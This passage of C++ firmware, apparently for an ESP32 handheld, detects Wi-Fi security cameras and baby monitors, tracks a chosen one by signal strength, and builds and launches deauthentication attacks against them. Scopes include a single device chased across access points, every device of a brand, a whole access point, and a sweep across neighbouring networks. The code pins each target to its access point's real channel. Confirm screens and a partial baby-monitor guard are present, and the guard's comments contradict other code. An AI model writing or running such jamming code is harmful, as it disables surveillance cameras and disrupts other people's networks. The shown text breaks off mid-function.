inline bool isDeauthChannel(uint8_t ch) {
  return (ch >= 1 && ch <= 14) || (ch >= 32 && ch <= 177);
}

bool isWholeAp(const Detection& item) {
  return memcmp(item.addressBytes, item.bssid, 6) == 0;
}

bool sameLink(const DeauthLink& left, const DeauthLink& right) {
  return left.channel == right.channel &&
         memcmp(left.bssid, right.bssid, sizeof(left.bssid)) == 0 &&
         memcmp(left.destination, right.destination,
                sizeof(left.destination)) == 0;
}

bool addDetectionToPlan(const Detection& item, DeauthTarget& plan) {
  // Baby monitors are never a deauth target. This device will not knock a baby
  // monitor offline in ANY scope (single device, all-of-brand, or cross-AP
  // sweep): every plan link is funnelled through here, so a baby-classed device
  // is dropped before it can ever be added. (Deliberate safety choice.)
  if (item.deviceClass == static_cast<uint8_t>(DeviceClass::BabyMonitor))
    return false;
  if (!item.hasBssid || !isDeauthChannel(item.channel) ||
      plan.count >= MAX_DEAUTH_TARGETS)
    return false;

  DeauthLink link{};
  memcpy(link.camera, item.addressBytes, sizeof(link.camera));
  memcpy(link.bssid, item.bssid, sizeof(link.bssid));
  if (isWholeAp(item))
    memset(link.destination, 0xFF, sizeof(link.destination));
  else
    memcpy(link.destination, item.addressBytes, sizeof(link.destination));
  link.channel = item.channel;
  strlcpy(link.ssid, item.ssid, sizeof(link.ssid));

  for (uint8_t index = 0; index < plan.count; index++) {
    if (sameLink(plan.links[index], link))
      return false;
  }

  plan.links[plan.count++] = link;
  if (isWholeAp(item))
    plan.includesApScope = true;
  return true;
}

bool hasClientForBssid(const Detection* snapshot, uint8_t count,
                       const char* vendor, const uint8_t* bssid) {
  for (uint8_t index = 0; index < count; index++) {
    const Detection& item = snapshot[index];
    if (strcmp(item.vendor, vendor) == 0 && item.hasBssid &&
        isDeauthChannel(item.channel) && !isWholeAp(item) &&
        memcmp(item.bssid, bssid, sizeof(item.bssid)) == 0)
      return true;
  }
  return false;
}

// Resolve every detected device to its access point's authoritative channel and
// network name, using the beacon-sourced AP table. This is the heart of the
// "same rules as targeted deauth" fix: the passive sniffer stores whatever
// channel the radio happened to be parked on (overlap leakage puts a ch-6 AP's
// frames in the ch-4 bucket), so deauthing on that channel misses. The AP's own
// beacon declares its real channel, so we pin each link to that instead, and
// carry the SSID so the UI shows the network name rather than a bare BSSID.
void resolveApLinks(Detection* snapshot, uint8_t count) {
  for (uint8_t i = 0; i < count; i++) {
    Detection& dev = snapshot[i];
    if (!dev.hasBssid)
      continue;
    uint8_t apChannel = 0;
    char apSsid[20] = {0};
    if (lookupApInfo(dev.bssid, apChannel, apSsid, sizeof(apSsid)) &&
        apChannel != 0) {
      dev.channel = apChannel;                 // authoritative beacon channel
      if (apSsid[0])
        strlcpy(dev.ssid, apSsid, sizeof(dev.ssid));
    }
  }
}

void buildDeauthPlan(const Detection* snapshot, uint8_t count,
                     const Detection& selected, bool sameBrand,
                     DeauthTarget& plan) {
  memset(&plan, 0, sizeof(plan));
  snprintf(plan.vendor, sizeof(plan.vendor), "%s", selected.vendor);
  plan.sameBrand = sameBrand;
  plan.babyMonitor =
      selected.deviceClass == static_cast<uint8_t>(DeviceClass::BabyMonitor);

  if (!sameBrand) {
    addDetectionToPlan(selected, plan);
    return;
  }

  for (uint8_t index = 0; index < count; index++) {
    const Detection& item = snapshot[index];
    if (strcmp(item.vendor, selected.vendor) != 0)
      continue;

    // If individual camera links were observed behind this AP, do not add a
    // redundant AP-wide broadcast target as well. Keep the AP target as a
    // fallback for brands/topologies where only the AP itself was observed.
    if (isWholeAp(item) &&
        hasClientForBssid(snapshot, count, selected.vendor, item.bssid))
      continue;
    addDetectionToPlan(item, plan);
  }
}

void buildApScopePlan(const Detection& selected, DeauthTarget& plan) {
  memset(&plan, 0, sizeof(plan));
  // Never build a whole-AP broadcast scope around a baby monitor. (This path
  // writes link[0] directly, bypassing addDetectionToPlan's guard, so it is
  // enforced again here.) Leaves an empty (count==0) plan, which launches
  // nothing.
  if (selected.deviceClass == static_cast<uint8_t>(DeviceClass::BabyMonitor))
    return;
  snprintf(plan.vendor, sizeof(plan.vendor), "%s", selected.vendor);
  memcpy(plan.links[0].camera, selected.addressBytes,
         sizeof(plan.links[0].camera));
  memcpy(plan.links[0].bssid, selected.bssid,
         sizeof(plan.links[0].bssid));
  memset(plan.links[0].destination, 0xFF,
         sizeof(plan.links[0].destination));
  plan.links[0].channel = selected.channel;
  strlcpy(plan.links[0].ssid, selected.ssid, sizeof(plan.links[0].ssid));
  plan.count = 1;
  plan.includesApScope = true;
  plan.apOnly = true;
  plan.babyMonitor =
      selected.deviceClass == static_cast<uint8_t>(DeviceClass::BabyMonitor);
}

// True if any observed client link (not an AP-wide entry) sits behind this
// BSSID, regardless of vendor. Used to drop a redundant AP broadcast from the
// cross-AP sweep when specific clients behind that AP are already included.
bool hasClientBehind(const Detection* snapshot, uint8_t count,
                     const uint8_t* bssid) {
  for (uint8_t index = 0; index < count; index++) {
    const Detection& item = snapshot[index];
    if (item.hasBssid && isDeauthChannel(item.channel) &&
        !isWholeAp(item) &&
        memcmp(item.bssid, bssid, sizeof(item.bssid)) == 0)
      return true;
  }
  return false;
}

// Cross-AP sweep: every link-ready candidate in the (already class-filtered)
// snapshot, each carrying its own BSSID and channel, so the deauth loop hops
// across every access point and network -- different routers, different ISPs,
// different vendors -- not just the one AP the selected device sits on.
void buildAllFoundPlan(const Detection* snapshot, uint8_t count,
                       DeauthTarget& plan) {
  memset(&plan, 0, sizeof(plan));
  snprintf(plan.vendor, sizeof(plan.vendor), "%s", "All");
  plan.allFound = true;
  bool anyBaby = false;
  for (uint8_t index = 0; index < count; index++) {
    const Detection& item = snapshot[index];
    if (isWholeAp(item) && hasClientBehind(snapshot, count, item.bssid))
      continue;
    if (addDetectionToPlan(item, plan) &&
        item.deviceClass == static_cast<uint8_t>(DeviceClass::BabyMonitor))
      anyBaby = true;
  }
  plan.babyMonitor = anyBaby;
}

void drawScopeOption(int16_t y, const String& label, bool selected,
                     bool enabled = true) {
  const uint16_t background = selected ? TFT_RED : TFT_BLACK;
  const uint16_t foreground = selected ? TFT_WHITE :
      (enabled ? TFT_RED : TFT_DARKGREY);
  display_obj.tft.fillRect(0, y, nbScreenW(), 13, background);
  display_obj.tft.setTextColor(foreground, background);
  display_obj.tft.drawString(label, 2, y + 2, 1);
}

void drawDeauthScope(const Detection& item, const DeauthTarget& brandPlan,
                     const DeauthTarget& allPlan, uint8_t scopeChoice,
                     bool brandAvailable) {
  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_RED);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_RED);
  display_obj.tft.drawString("TARGET SCOPE", nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);

  String brandLine = String("All ") + item.vendor;
  if (brandAvailable)
    brandLine += String(" (") + brandPlan.count + ")";
  else
    brandLine += " unavailable";
  String allLine = String("All found any AP (") + allPlan.count + ")";

  // Four options kept inside the top ~72px so they stay on the short dongle
  // panel (nbScreenH()==80 there); the address/footer below are visible on the
  // taller D-pad boards.
  drawScopeOption(18, "This device (follow)", scopeChoice == 0);
  drawScopeOption(31, brandLine, scopeChoice == 1, brandAvailable);
  drawScopeOption(44, "This AP (all clients)", scopeChoice == 2);
  // "All found" is a cross-AP sweep of every device of the class; in Any-Device
  // mode that would be the whole neighbourhood, so it is disabled there.
  drawScopeOption(57, allLine, scopeChoice == 3, activeFilter != FILTER_ALL);

  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(item.address, 2, 72, 1);
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.drawString("Tap: change scope", 2, 84, 1);
    display_obj.tft.drawString("Hold: continue", 2, 98, 1);
  #else
    display_obj.tft.drawString("Up/Down: scope", 2, 84, 1);
    display_obj.tft.drawString("Center: continue", 2, 98, 1);
    display_obj.tft.drawString("Left: cancel", 2, 112, 1);
  #endif
}

void drawDeauthConfirm(const DeauthTarget& plan) {
  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_RED);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_RED);
  display_obj.tft.drawString("AUTHORIZED TEST?", nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  display_obj.tft.drawString(plan.vendor, 2, 22, 1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(String("Targets: ") + plan.count, 2, 36, 1);
  display_obj.tft.drawString(plan.apOnly ? "Scope: this AP" :
                             (plan.allFound ? "Scope: all found" :
                             (plan.sameBrand ? "Scope: same brand" :
                              "Scope: one device")), 2, 50, 1);
  display_obj.tft.drawString(plan.apOnly ? "Affects ALL AP clients" :
                             (plan.includesApScope ? "Includes AP scope" :
                              "Client links only"), 2, 64, 1);
  if (plan.babyMonitor) {
    display_obj.tft.setTextColor(TFT_ORANGE, TFT_BLACK);
    display_obj.tft.drawString("! Baby monitor target", 2, 81, 1);
  } else {
    display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
    display_obj.tft.drawString("Runs until manual exit", 2, 81, 1);
  }
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.drawString("Hold: FIRE", 2, 99, 1);
    display_obj.tft.drawString("Tap: cancel", 2, 113, 1);
  #else
    display_obj.tft.drawString("Center:start", 2, 99, 1);
    display_obj.tft.drawString("Left:cancel", 2, 113, 1);
  #endif
}

// Extra gate shown only when a bulk scope (whole AP, or every device of a
// brand) is aimed at a baby monitor. A single-target baby-monitor deauth does
// not trigger this; a bulk one can knock a real infant monitor offline in a
// neighboring unit, so it takes a second, deliberate confirmation.
void drawBabyBulkWarning(const DeauthTarget& plan) {
  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_ORANGE);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_BLACK, TFT_ORANGE);
  display_obj.tft.drawString("BABY MONITOR - BULK", nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextWrap(true);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.setCursor(2, 20);
  display_obj.tft.print(F("This will knock offline EVERY matching baby "
                          "monitor in range - which may include a real "
                          "infant monitor nearby, not just yours."));
  display_obj.tft.setTextWrap(false);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(String("Targets: ") + plan.count, 2, 74, 1);
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.drawString("Hold: confirm bulk", 2, 98, 1);
    display_obj.tft.drawString("Tap: cancel", 2, 112, 1);
  #else
    display_obj.tft.drawString("Center: confirm bulk", 2, 98, 1);
    display_obj.tft.drawString("Left: cancel", 2, 112, 1);
  #endif
}

void drawDeauthPreflight(const DeauthTarget& plan, uint8_t selected) {
  if (plan.count == 0)
    return;
  if (selected >= plan.count)
    selected = plan.count - 1;

  char camera[18]{};
  char bssid[18]{};
  formatAddress(plan.links[selected].camera, camera, sizeof(camera));
  formatAddress(plan.links[selected].bssid, bssid, sizeof(bssid));

  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, TFT_RED);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_RED);
  display_obj.tft.drawString(
      String("PREFLIGHT ") + (selected + 1) + "/" + plan.count,
      nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(String("CAM ") + camera, 2, 20, 1);
  display_obj.tft.drawString(String("AP  ") +
      (plan.links[selected].ssid[0] ? String(plan.links[selected].ssid)
                                    : String(bssid)), 2, 34, 1);
  display_obj.tft.drawString(
      String("CH ") + plan.links[selected].channel +
      ((plan.links[selected].destination[0] & 0x01) ? "  AP broadcast" :
       "  client link"), 2, 48, 1);
  display_obj.tft.drawString("TX OK:0  FAIL:0", 2, 62, 1);
  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  display_obj.tft.drawString("OK = driver accepted", 2, 78, 1);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.drawString("Tap: browse targets", 2, 98, 1);
    display_obj.tft.drawString("Hold: continue", 2, 112, 1);
  #else
    display_obj.tft.drawString("Up/Down:browse C:auth", 2, 98, 1);
    display_obj.tft.drawString("Left:scope", 2, 112, 1);
  #endif
}

}  // namespace

void run(bool fromSerial, uint8_t classFilter) {
  applyFilter(classFilter);
  if (!ensureBuffers()) { showError("Out of memory for Camera Detector."); return; }
  releaseControls();
  resetResults();
  const esp_err_t error = startPassiveScan();

  uint8_t selected = 0;
  bool detailView = false;
  uint32_t drawnRevision = UINT32_MAX;
  uint32_t nextRefresh = 0;
  uint32_t nextChannelHop = millis() + CHANNEL_DWELL_MS;
  uint32_t nextCamSerial = 0;
  scanChannel = 1;
  scanChannelIdx = 0;
  #ifdef SINGLE_BUTTON_NAV
    NyanBoxInput::SingleButton sbState;   // BOOT: tap=next, hold=exit
  #endif
  if (fromSerial) while (Serial.available()) Serial.read();

  if (error != ESP_OK)
    showError("Passive Wi-Fi scan could not start.");

  while (true) {
    #ifdef SINGLE_BUTTON_NAV
      const NyanBoxInput::Event sbEv = NyanBoxInput::poll(c_btn, sbState);
      if (sbEv == NyanBoxInput::HOLD)      // hold BOOT = exit
        break;
    #else
      if (c_btn.justPressed())
        break;
    #endif
    if (fromSerial && Serial.available()) {  // web "Stop"/stopscan ends the tool
      while (Serial.available()) Serial.read();
      break;
    }

    if (error == ESP_OK &&
        static_cast<int32_t>(millis() - nextChannelHop) >= 0) {
      advanceScanChannel();  // walk the dual-band set (2.4 + 5 GHz), not just 1-11
      nextChannelHop = millis() + CHANNEL_DWELL_MS;
    }

    // Count only the candidates matching the active class filter, so D-pad /
    // tap navigation never selects past the filtered list the user sees.
    const uint8_t count = copyResults(uiSnapshot);
    uint32_t revision = 0;
    portENTER_CRITICAL(&resultMux);
    revision = resultRevision;
    portEXIT_CRITICAL(&resultMux);

    if (count == 0)
      selected = 0;
    else if (selected >= count)
      selected = count - 1;

    bool redraw = revision != drawnRevision;
    #ifdef SINGLE_BUTTON_NAV
      // One BOOT button: tap cycles the live list (wrapping). No detail view
      // (needs L/R); hold exits (handled at the top of the loop).
      if (sbEv == NyanBoxInput::TAP && count > 0) {
        selected = (selected + 1) % count;
        redraw = true;
      }
    #else
    if (u_btn.justPressed() && selected > 0) {
      selected--;
      redraw = true;
    }
    if (d_btn.justPressed() && selected + 1 < count) {
      selected++;
      redraw = true;
    }
    if (r_btn.justPressed() && count > 0) {
      detailView = true;
      redraw = true;
    }
    if (l_btn.justPressed() && detailView) {
      detailView = false;
      redraw = true;
    }
    #endif
    if (static_cast<int32_t>(millis() - nextRefresh) >= 0) {
      nextRefresh = millis() + (detailView ? 1000 : CHANNEL_DWELL_MS);
      redraw = true;
    }

    if (error == ESP_OK && redraw) {
      if (detailView)
        drawDetail(selected);
      else
        drawList(selected);
      drawnRevision = revision;
    }
    // Serial telemetry for the web remote: dump the candidate list every ~2s.
    if (fromSerial && static_cast<int32_t>(millis() - nextCamSerial) >= 0) {
      nextCamSerial = millis() + 2000;
      const uint8_t n = copyResults(uiSnapshot);
      Serial.printf("[CAM] %u candidate(s), ch%u\n", (unsigned)n,
                    (unsigned)scanChannel);
      for (uint8_t i = 0; i < n && i < 12; i++) {
        const Detection& cam = uiSnapshot[i];
        const char conf = cam.confidence >= CONFIDENCE_HIGH ? 'H' :
            (cam.confidence >= CONFIDENCE_MEDIUM ? 'M' : 'L');
        Serial.printf("  %2u [%c] %-11s %s %ddBm ch%u %s\n", (unsigned)i, conf,
                      cam.vendor, cam.address, (int)cam.rssi,
                      (unsigned)cam.channel, cam.ssid[0] ? cam.ssid : "(hidden)");
      }
    }
    delay(5);
  }

  stopPassiveScan();
  releaseControls();
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextWrap(false);
  display_obj.tft.setTextSize(1);
}

// Draw the "getting warmer" signal meter for the camera hunt. closeness is
// mapped from RSSI (about -90 dBm = far/cold .. -35 dBm = close/hot). No buzzer
// on these boards, so the cue is visual: a big bar + percentage + WARMER/COLDER.
void drawHuntMeter(const char* vendor, const char* mac, int rssi, int trend,
                   bool live) {
  int clamped = rssi;
  if (clamped < -90) clamped = -90;
  if (clamped > -35) clamped = -35;
  const int pct = (clamped + 90) * 100 / 55;   // 0..100
  uint16_t col = TFT_BLUE;
  if (pct >= 80)      col = TFT_RED;
  else if (pct >= 60) col = TFT_ORANGE;
  else if (pct >= 40) col = TFT_YELLOW;
  else if (pct >= 20) col = TFT_GREEN;

  display_obj.tft.fillScreen(TFT_BLACK);
  display_obj.tft.fillRect(0, 0, nbScreenW(), HEADER_HEIGHT, col);
  display_obj.tft.setTextDatum(TC_DATUM);
  display_obj.tft.setTextSize(1);
  display_obj.tft.setTextColor(TFT_WHITE, col);
  display_obj.tft.drawString("CAMERA HUNT", nbScreenW() / 2, 4, 1);
  display_obj.tft.setTextDatum(TL_DATUM);

  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  display_obj.tft.drawString(String(vendor) + " " + mac, 2, 20, 1);

  const int16_t bx = 8, bw = nbScreenW() - 16, by = 34, bh = 18;
  display_obj.tft.drawRect(bx, by, bw, bh, TFT_WHITE);
  if (live)
    display_obj.tft.fillRect(bx + 1, by + 1, (bw - 2) * pct / 100, bh - 2, col);

  display_obj.tft.setTextColor(col, TFT_BLACK);
  display_obj.tft.setTextSize(2);
  display_obj.tft.drawString(live ? (String(pct) + "%") : String("--"), 2, 58, 1);
  display_obj.tft.setTextSize(1);

  display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  if (!live)
    display_obj.tft.drawString("SEARCHING - move around", 2, 84, 1);
  else if (trend > 1)
    display_obj.tft.drawString(">> WARMER >>", 2, 84, 1);
  else if (trend < -1)
    display_obj.tft.drawString("<< COLDER <<", 2, 84, 1);
  else
    display_obj.tft.drawString("steady", 2, 84, 1);
  display_obj.tft.drawString(String(rssi) + " dBm", 2, 98, 1);

  display_obj.tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  #ifdef SINGLE_BUTTON_NAV
    display_obj.tft.drawString("Hold BOOT: exit", 2, nbScreenH() - 10, 1);
  #else
    display_obj.tft.drawString("Center/Left: exit", 2, nbScreenH() - 10, 1);
  #endif
}

void huntCamera(uint8_t classFilter) {
  applyFilter(classFilter);
  if (!ensureBuffers()) { showError("Out of memory for Camera Hunt."); return; }
  releaseControls();
  resetResults();
  const esp_err_t error = startPassiveScan();
  if (error != ESP_OK) showError("Passive scan could not start.");

  // ---- phase 1: browse the detected cameras and pick one ----
  uint8_t selected = 0;
  uint32_t drawnRevision = UINT32_MAX;
  uint32_t nextRefresh = 0;
  uint32_t nextChannelHop = millis() + CHANNEL_DWELL_MS;
  scanChannel = 1;
  scanChannelIdx = 0;
  Detection target{};
  bool picked = false;
  #ifdef SINGLE_BUTTON_NAV
    NyanBoxInput::SingleButton sbState;
  #endif

  while (error == ESP_OK) {
    #ifdef SINGLE_BUTTON_NAV
      const NyanBoxInput::Event sbEv = NyanBoxInput::poll(c_btn, sbState);
    #else
      if (c_btn.justPressed()) break;   // exit
    #endif
    if (static_cast<int32_t>(millis() - nextChannelHop) >= 0) {
      advanceScanChannel();
      nextChannelHop = millis() + CHANNEL_DWELL_MS;
    }
    const uint8_t count = copyResults(uiSnapshot);
    if (count == 0) selected = 0;
    else if (selected >= count) selected = count - 1;

    uint32_t revision;
    portENTER_CRITICAL(&resultMux);
    revision = resultRevision;
    portEXIT_CRITICAL(&resultMux);
    bool redraw = revision != drawnRevision;

    bool doPick = false;
    #ifdef SINGLE_BUTTON_NAV
      if (sbEv == NyanBoxInput::TAP && count > 0) {
        selected = (selected + 1) % count; redraw = true;
      }
      if (sbEv == NyanBoxInput::HOLD) { if (count > 0) doPick = true; else break; }
    #else
      if (u_btn.justPressed() && selected > 0) { selected--; redraw = true; }
      if (d_btn.justPressed() && selected + 1 < count) { selected++; redraw = true; }
      if (r_btn.justPressed() && count > 0) doPick = true;
      if (l_btn.justPressed()) break;   // exit
    #endif

    if (doPick) { target = uiSnapshot[selected]; picked = true; break; }

    if (static_cast<int32_t>(millis() - nextRefresh) >= 0) {
      nextRefresh = millis() + CHANNEL_DWELL_MS; redraw = true;
    }
    if (redraw) { drawList(selected); drawnRevision = revision; }
    delay(5);
  }

  // ---- phase 2: hunt the picked camera by signal strength ----
  if (picked) {
    if (isDeauthChannel(target.channel))
      esp_wifi_set_channel(target.channel, WIFI_SECOND_CHAN_NONE);
    char mac[18]{};
    formatAddress(target.addressBytes, mac, sizeof(mac));
    float smooth = target.rssi;
    int lastShown = static_cast<int>(smooth);
    uint32_t nextDraw = 0;
    #ifdef SINGLE_BUTTON_NAV
      NyanBoxInput::SingleButton hs;
    #endif
    while (true) {
      #ifdef SINGLE_BUTTON_NAV
        if (NyanBoxInput::poll(c_btn, hs) == NyanBoxInput::HOLD) break;
      #else
        if (c_btn.justPressed() || l_btn.justPressed()) break;
      #endif
      const uint8_t n = copyResults(uiSnapshot);
      int rssi = -100; uint32_t seen = 0; bool found = false;
      for (uint8_t i = 0; i < n; i++) {
        if (memcmp(uiSnapshot[i].addressBytes, target.addressBytes, 6) == 0) {
          rssi = uiSnapshot[i].rssi; seen = uiSnapshot[i].lastSeen; found = true; break;
        }
      }
      const bool live = found && (millis() - seen < 2500);
      if (live) smooth = smooth * 0.7f + rssi * 0.3f;
      if (static_cast<int32_t>(millis() - nextDraw) >= 0) {
        nextDraw = millis() + 150;
        const int shown = static_cast<int>(smooth);
        drawHuntMeter(target.vendor, mac, shown, shown - lastShown, live);
        lastShown = shown;
      }
      delay(5);
    }
  }

  stopPassiveScan();
  releaseControls();
  display_obj.tft.setTextDatum(TL_DATUM);
  display_obj.tft.setTextWrap(false);
  display_obj.tft.setTextSize(1);
}

bool selectDeauthTarget(DeauthTarget& target, uint8_t classFilter) {
  applyFilter(classFilter);
  memset(&target, 0, sizeof(target));
  if (!ensureBuffers()) { showError("Out of memory for Camera Detector."); return false; }
  releaseControls();
  resetResults();
  const esp_err_t error = startPassiveScan();

  uint8_t selected = 0;
  bool choosingScope = false;
  bool preflighting = false;
  bool confirming = false;
  bool babyAck = false;  // operator acknowledged the bulk baby-monitor warning
  uint8_t scopeChoice = 0;
  uint8_t preflightIndex = 0;
  bool brandAvailable = false;
  static Detection pending{};
  static DeauthTarget individualPlan{};
  static DeauthTarget brandPlan{};
  static DeauthTarget allFoundPlan{};
  memset(&pending, 0, sizeof(pending));
  memset(&individualPlan, 0, sizeof(individualPlan));
  memset(&brandPlan, 0, sizeof(brandPlan));
  memset(&allFoundPlan, 0, sizeof(allFoundPlan));
  uint32_t drawnRevision = UINT32_MAX;
  uint32_t nextRefresh = 0;
  uint32_t nextChannelHop = millis() + CHANNEL_DWELL_MS;
  scanChannel = 1;
  scanChannelIdx = 0;
  bool accepted = false;
  #ifdef SINGLE_BUTTON_NAV
    NyanBoxInput::SingleButton sbState;   // BOOT: tap=cycle, hold=confirm/advance
  #endif

  if (error != ESP_OK)
    showError("Passive camera scan could not start.");

  while (true) {
    #ifdef SINGLE_BUTTON_NAV
      const NyanBoxInput::Event sbEv = NyanBoxInput::poll(c_btn, sbState);
    #endif
    if (confirming) {
      // A bulk scope (whole AP, or every device of a brand) aimed at a baby
      // monitor requires one more deliberate confirmation than a camera does.
      const bool bulkBaby =
          target.babyMonitor && (target.apOnly || target.count > 1);
      #ifdef SINGLE_BUTTON_NAV
        if (sbEv == NyanBoxInput::HOLD) {
          if (bulkBaby && !babyAck) { babyAck = true; drawBabyBulkWarning(target); }
          else { accepted = true; break; }                           // hold = FIRE
        }
        else if (sbEv == NyanBoxInput::TAP) break;                   // tap  = cancel
      #else
      if (l_btn.justPressed()) {
        confirming = false;
        babyAck = false;
        preflighting = true;
        drawDeauthPreflight(target, preflightIndex);
        releaseControls();
      }
      else if (c_btn.justPressed()) {
        if (bulkBaby && !babyAck) {
          babyAck = true;
          drawBabyBulkWarning(target);
          releaseControls();
        } else {
          accepted = true;
          break;
        }
      }
      #endif
      delay(5);
      continue;
    }

    if (preflighting) {
      #ifdef SINGLE_BUTTON_NAV
        if (sbEv == NyanBoxInput::TAP && target.count > 1) {      // tap = next target
          preflightIndex = (preflightIndex + 1) % target.count;
          drawDeauthPreflight(target, preflightIndex);
        }
        else if (sbEv == NyanBoxInput::HOLD) {                    // hold = continue
          preflighting = false;
          confirming = true;
          babyAck = false;
          drawDeauthConfirm(target);
        }
      #else
      const bool upPressed = u_btn.justPressed();
      const bool downPressed = d_btn.justPressed();
      if (l_btn.justPressed()) {
        preflighting = false;
        choosingScope = true;
        drawDeauthScope(pending, brandPlan, allFoundPlan, scopeChoice,
                        brandAvailable);
        releaseControls();
      }
      else if ((upPressed || downPressed) && target.count > 1) {
        if (upPressed)
          preflightIndex = preflightIndex == 0 ? target.count - 1 :
              preflightIndex - 1;
        else
          preflightIndex = (preflightIndex + 1) % target.count;
        drawDeauthPreflight(target, preflightIndex);
        releaseControls();
      }
      else if (c_btn.justPressed()) {
        preflighting = false;
        confirming = true;
        babyAck = false;
        drawDeauthConfirm(target);
        releaseControls();
      }
      #endif
      delay(5);
      continue;
    }

    if (choosingScope) {
      #ifdef SINGLE_BUTTON_NAV
        if (sbEv == NyanBoxInput::TAP) {                 // tap = next scope option
          do {
            scopeChoice = (scopeChoice + 1) % 4;
          } while ((scopeChoice == 1 && !brandAvailable) ||
                 (scopeChoice == 3 && activeFilter == FILTER_ALL));
          drawDeauthScope(pending, brandPlan, allFoundPlan, scopeChoice,
                          brandAvailable);
        }
        else if (sbEv == NyanBoxInput::HOLD) {           // hold = confirm scope
          if (scopeChoice == 2)
            buildApScopePlan(pending, target);
          else if (scopeChoice == 3)
            target = allFoundPlan;
          else
            target = scopeChoice == 1 ? brandPlan : individualPlan;
          // Scope 0 (single device) = lockdown/follow: chase this MAC across
          // APs and bands rather than pinning to the one BSSID it was seen on.
          target.follow = (scopeChoice == 0);
          choosingScope = false;
          preflighting = true;
          preflightIndex = 0;
          drawDeauthPreflight(target, preflightIndex);
        }
      #else
      const bool upPressed = u_btn.justPressed();
      const bool downPressed = d_btn.justPressed();
      if (l_btn.justPressed()) {
        choosingScope = false;
        drawnRevision = UINT32_MAX;
        releaseControls();
      }
      else if (upPressed || downPressed) {
        const int8_t direction = upPressed ? -1 : 1;
        do {
          scopeChoice = (scopeChoice + direction + 4) % 4;
        } while ((scopeChoice == 1 && !brandAvailable) ||
                 (scopeChoice == 3 && activeFilter == FILTER_ALL));
        drawDeauthScope(pending, brandPlan, allFoundPlan, scopeChoice,
                        brandAvailable);
        releaseControls();
      }
      else if (c_btn.justPressed()) {
        if (scopeChoice == 2)
          buildApScopePlan(pending, target);
        else if (scopeChoice == 3)
          target = allFoundPlan;
        else
          target = scopeChoice == 1 ? brandPlan : individualPlan;
        // Scope 0 (single device) = lockdown/follow: chase this MAC across APs
        // and bands rather than pinning to the one BSSID it was seen on.
        target.follow = (scopeChoice == 0);
        choosingScope = false;
        preflighting = true;
        preflightIndex = 0;
        drawDeauthPreflight(target, preflightIndex);
        releaseControls();
      }
      #endif
      delay(5);
      continue;
    }

    #ifndef SINGLE_BUTTON_NAV
    if (c_btn.justPressed())
      break;
    #endif

    if (error == ESP_OK &&
        static_cast<int32_t>(millis() - nextChannelHop) >= 0) {
      advanceScanChannel();  // walk the dual-band set (2.4 + 5 GHz), not just 1-11
      nextChannelHop = millis() + CHANNEL_DWELL_MS;
    }

    const uint8_t count = copyResults(uiSnapshot);
    uint32_t revision = 0;
    portENTER_CRITICAL(&resultMux);
    revision = resultRevision;
    portEXIT_CRITICAL(&resultMux);

    if (count == 0)
      selected = 0;
    else if (selected >= count)
      selected = count - 1;

    bool redraw = revision != drawnRevision;
    #ifdef SINGLE_BUTTON_NAV
      // tap = next camera (wrap); hold = select highlighted camera, or exit the
      // picker if no camera has been detected yet.
      if (sbEv == NyanBoxInput::TAP && count > 0) {
        selected = (selected + 1) % count;
        redraw = true;
      }
      if (sbEv == NyanBoxInput::HOLD && count == 0)
        break;                       // nothing to target -> leave
      const bool doSelect = (sbEv == NyanBoxInput::HOLD) && count > 0;
    #else
      if (u_btn.justPressed() && selected > 0) {
        selected--;
        redraw = true;
      }
      if (d_btn.justPressed() && selected + 1 < count) {
        selected++;
        redraw = true;
      }
      const bool doSelect = r_btn.justPressed() && count > 0;
    #endif
    if (doSelect) {
      // Pin every candidate to its AP's real beacon channel + name before any
      // plan is built, so the deauth targets the channel the AP actually uses.
      resolveApLinks(uiSnapshot, count);
      if (uiSnapshot[selected].hasBssid &&
          isDeauthChannel(uiSnapshot[selected].channel)) {
        pending = uiSnapshot[selected];
